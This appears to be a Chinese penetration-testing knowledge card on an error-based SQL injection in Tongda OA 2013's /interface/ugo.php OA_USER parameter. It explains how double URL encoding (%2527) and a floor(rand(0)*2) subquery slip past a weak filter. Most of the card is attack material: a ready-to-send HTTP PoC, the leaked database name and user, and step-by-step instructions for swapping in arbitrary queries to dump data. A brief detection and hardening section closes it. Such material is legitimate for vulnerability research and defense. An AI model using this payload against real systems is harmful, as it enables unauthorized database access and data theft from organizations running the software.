---
id: web-generic-sqli-tongda-oa-2013-ugo-oa-user-double-urlencode-error-injection
title: 通达OA 2013 /interface/ugo.php OA_USER 双重 URL 编码报错注入：urldecode 后拼入 USER 查询，绕 union/into 过滤
type: scenario
domain: web
path: web/generic/sqli
technique: tongda-oa-2013-ugo-oa-user-error-based-sqli
aliases:
- 通达OA ugo.php 注入
- OA_USER 注入
- ext_login_check SQL注入
- '%2527 双重编码'
tags:
- sqli
- tongda-oa
- php
- error-based
- urldecode
- oa
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V850
  verified_at: '2026-11-16T08:35:17+08:00'
  notes: 已对照原文与图08-14 核对：ugo.php 先 urldecode()（故需 %2527 双重编码）、ext_login_check 直拼 SELECT * from USER where USER_ID='..' or BYNAME='..'、exequery 在 !LOG 时仅拦 union+select 与 into outfile/dumpfile、floor(rand(0)*2) 子查询报错回显 td_oa|root@127.0.0.1|1 均与卡片/PoC 完全一致。auth.php、go.php 因 str_replace 过滤且原文未复现已正确排除。原目标为 2013 环境版本，无受影响区间，未设 versions。dedup 与 2015/2017 卡 related 不同机制；dup-scan 无本卡 pair。
---

## 一句话结论

通达OA 2013 的 `/interface/ugo.php` 先对 `OA_USER` 做一次显式 `urldecode`，再把它拼进 `SELECT * from USER where USER_ID='...' or BYNAME='...'` 并执行；由于 PHP 已自动解码一次，攻击者用 `%2527` 才能把单引号送进 SQL。`exequery` 只拦 `union select` 与 `into outfile/dumpfile`，用 `and 1=(select ... floor(rand(0)*2) ...)` 的子查询报错即可绕过并回显数据库名/用户。

## 原理

- **解码过程**：`/interface/ugo.php` 接收 `OA_USER` 后调用 `urldecode($OA_USER)`，再传给 `ext_login_check`；PHP 对查询参数已经自动 URL 解码一次，所以请求里要写 `%2527`，第一次解码得到 `%27`，显式 `urldecode` 再得到 `'`。
- **注入点**：`ext_login_check($USERNAME)` 中 `$query = "SELECT * from USER where USER_ID='" . $USERNAME . "' or BYNAME='{$USERNAME}'";` 直接拼接后 `exequery($connection, $query)`，最终 `@mysql_query($Q, $C)`。
- **过滤器**：`exequery` 在 `!$LOG` 时检查 `union` 后是否跟 `select`、`into` 后是否跟 `outfile/dumpfile`，命中就 `exit`；它不拦子查询、`and`、`select` 单独出现、`floor/rand/concat` 等函数。
- **报错注入**：payload 用 `and 1=(select 1 from(select count(*),concat((select database()),0x7c,user(),0x7c,floor(rand(0)*2))x from information_schema.tables group by x limit 0,1)a)`；`floor(rand(0)*2)` 在 `group by` 聚合时触发 `Duplicate entry ... for key 'group_key'`，MySQL 错误信息带出 `database()`、`user()`，页面直接回显 SQL 与错误。
- **为什么绕过滤**：整个 payload 没有 `union select` 连写，也没有 `into outfile/dumpfile`，过滤器按子串/位置检查不到；`and 1=(子查询)` 仍是合法 SQL，报错函数的输出即注入结果。

## 触发条件

- 目标为通达OA 2013（原文安装包与登录页版本），`/interface/ugo.php` 可访问。
- `OA_USER` 参数被显式 `urldecode` 后拼接执行，且 `exequery` 的 `LOG` 状态/过滤器如原文（不拦本 payload）。
- MySQL 的 `floor(rand(0)*2)` 报错行为可用（原文实测返回 `Duplicate entry 'td_oa|root@127.0.0.1|1' for key 'group_key'`）。

## 利用步骤

1. 访问 `/interface/ugo.php?OA_USER=a` 确认接口返回正常，记录响应特征。
2. 发送带 `%2527` 的报错 payload（见 PoC），观察页面是否回显 MySQL 错误与 `database()`/`user()`。
3. 替换 `concat((select database()),0x7c,user(),...)` 为任意查询（如 `select group_concat(table_name) from information_schema.tables where table_schema=database()`），继续用 `floor(rand(0)*2)` 报错带出数据。
4. 若目标关闭报错显示，可改为时间/布尔盲注或换用其它报错函数。

## PoC

```http
GET /interface/ugo.php?OA_USER=a%2527%20and%201=(select%201%20from(select%20count(*),concat((select%20database()),0x7c,user(),0x7c,floor(rand(0)*2))x%20from%20information_schema.tables%20group%20by%20x%20limit%200,1)a)%20and%20%25271%2527=%25271 HTTP/1.1
Host: target
```

```text
页面回显（原文）：
错误#1062: Duplicate entry 'td_oa|root@127.0.0.1|1' for key 'group_key'
SQL语句: SELECT * from USER where USER_ID='a' and 1=(select 1 from(select count(*),concat(database(),0x7c,user(),0x7c,floor(rand(0)*2))x from information_schema.tables group by x limit 0,1)a) and '1'='1
文件: /interface/ugo.php
```

## 变体与关联

- `/interface/go.php` 的 `APP_UNIT`/`OA_USER` 也走到同一 `ext_login_check`/`exequery`，但该文件先对引号等字符做 `str_replace` 过滤，原文在该版本上无法复现成功，不作为本卡利用路径；老版本可能可打。
- `/interface/auth.php` 对 `USER_ID` 有 `str_replace` 引号过滤，原文未在目标版本打通，跳过。
- 同一 OA 其它 SQL 注入与过滤绕过：2015 `retrieve_pwd.php` 盲注见 [[web-generic-sqli-tongda-oa-2015-retrieve-pwd-username-if-power-blind]]；2017 keywords 的 `@`\`'\`` 引号配对绕过见 [[web-generic-sqli-tongda-oa-2017-keywords-querystring-quote-pairing-bypass]]。
- 报错注入的通用 floor(rand) 原理可复用到其它 MySQL 注入点；本卡特点是双重 URL 编码与只拦 union/into 的弱过滤器。

## 检测与防御

- **修复**：`ext_login_check` 使用参数化查询/预处理，禁止字符串拼接；不要对已解码参数再次 `urldecode`；`exequery` 的黑名单改为白名单或直接移除，依赖数据库层的 prepared statement。
- **检测**：监控 `/interface/ugo.php` 的 `OA_USER` 含 `%2527`、`floor(`、`information_schema`、`concat(` 等特征；WAF 对双重编码做递归解码后检测；审计页面报错是否泄露 SQL。
- **加固**：关闭生产环境详细 SQL 报错；升级到修复版本，限制 `/interface/` 接口仅内网可信来源访问。
